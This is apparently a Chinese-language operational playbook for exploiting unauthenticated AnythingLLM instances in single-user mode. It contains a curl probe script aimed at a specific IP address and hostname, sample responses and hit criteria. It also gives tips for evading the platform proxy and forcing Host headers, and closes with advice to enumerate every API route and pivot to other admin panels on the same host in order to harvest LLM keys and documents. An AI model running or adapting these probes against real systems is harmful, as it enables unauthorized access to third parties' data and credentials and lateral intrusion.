# AnythingLLM 单用户模式未授权访问（RequiresAuth=false）

## 1. 指纹与前置
- 页面 title=`AnythingLLM`，响应头常见 `X-Powered-By: Express`。
- 默认服务端口 3001，常被反代到 443/80。
- 前提：直连源站（或无鉴权网关），且实例处于单用户模式（`MultiUserMode=false`）。

## 2. 探测脚本
```bash
TARGET="18.140.160.87"          # 换目标 IP/域名
VHOST="luckylaga88.ojqzq.com"   # 若为 IP 直连多站点，必须带正确 Host

echo "== setup-complete =="
curl -sk --noproxy '*' "https://${TARGET}/api/setup-complete" -H "Host: ${VHOST}" -H 'Accept: */*'

echo "== workspaces (no auth) =="
curl -sk --noproxy '*' "https://${TARGET}/api/workspaces" -H "Host: ${VHOST}" -H 'Accept: application/json'

echo "== system-vectors (no auth) =="
curl -sk --noproxy '*' "https://${TARGET}/api/system/system-vectors" -H "Host: ${VHOST}" -H 'Accept: application/json'
```

原始请求（curl -v 视角）：
```
GET /api/setup-complete HTTP/1.1
Host: <vhost>
User-Agent: Mozilla/5.0
Accept: */*
```
```
GET /api/workspaces HTTP/1.1
Host: <vhost>
Accept: application/json
```
```
GET /api/system/system-vectors HTTP/1.1
Host: <vhost>
Accept: application/json
```

## 3. 命中回显样例
```json
// GET /api/setup-complete -> 200
{"results":{"RequiresAuth":false,"AuthToken":false,"JWTSecret":false,
            "MultiUserMode":false,"StorageDir":"/app/server/storage",
            "OpenAiKey":false, "...":"..."}}
```
```json
// GET /api/workspaces -> 200（无 Cookie / 无 Bearer）
{"workspaces":[{"id":1,"name":"My Workspace","slug":"my-workspace",
                "createdAt":"2026-03-21T22:25:07.785Z"}]}
```
```json
// GET /api/system/system-vectors -> 200
{"vectorCount":0}
```

## 4. 判据
| 现象 | 结论 |
|---|---|
| `setup-complete` 200 且 `RequiresAuth=false` | 单用户无鉴权模式，管理 API 全开放 |
| `/api/workspaces` 无凭证 200 且含 workspace 对象 | 未授权读成立（关键证据） |
| `/api/system/system-vectors` 无凭证 200 | 系统级接口同样无鉴权 |
| 401 / 403 / `{"error":"Unauthorized"}` | 多用户模式，需登录，本条不适用 |

## 5. 影响面判定（决定严重度）
从 `setup-complete` 回显里逐字段看：
- `OpenAiKey` / `OpenAiModelPref` / `VectorDB` / `EmbeddingEngine` 等 Provider 字段是否 false；
- `JWTSecret=false` 说明未启用 JWT 鉴权；
- `vectorCount` 是否为 0。
若全部为 false 且 vectorCount=0 → 空实例，仅定 medium（暴露面在，但无数据）。
若任一 Provider key 非空，或 vectorCount>0 → 直接拿到第三方 LLM Key / 知识库文档，应为 high/critical。

## 6. 常见失败原因
1. **多用户模式**：运营方开了 MultiUserMode，所有 /api/* 返回 401，本条不适用。
2. **反代加了 Basic Auth / IP 白名单**：状态码 401 且带 `WWW-Authenticate`。
3. **Host 头不对**：同 IP 多 vhost 时落到默认站点，返回 404 或别的应用页面；用 `--resolve vhost:443:IP` 或显式 `-H 'Host:'`。
4. **走了平台代理**：探测被封时误判，先加 `--noproxy '*'` 直连。
5. **纯前端 200**：SPA 回落会把任意路径都返回 200 HTML；必须以 JSON body 里出现业务字段为准，不要只看状态码。

## 7. 后续可扩展面
- 从首页 bundle（`/assets/*.js`）提取完整 `/api/*` 路由表，逐条无凭证请求，筛只读接口（workspace 详情、文档列表、设置）。
- 同主机/同 IP 上常并存同一运营者的其他 AI 面板（如 Open WebUI）与内部管理面板，横向看一下更划算。
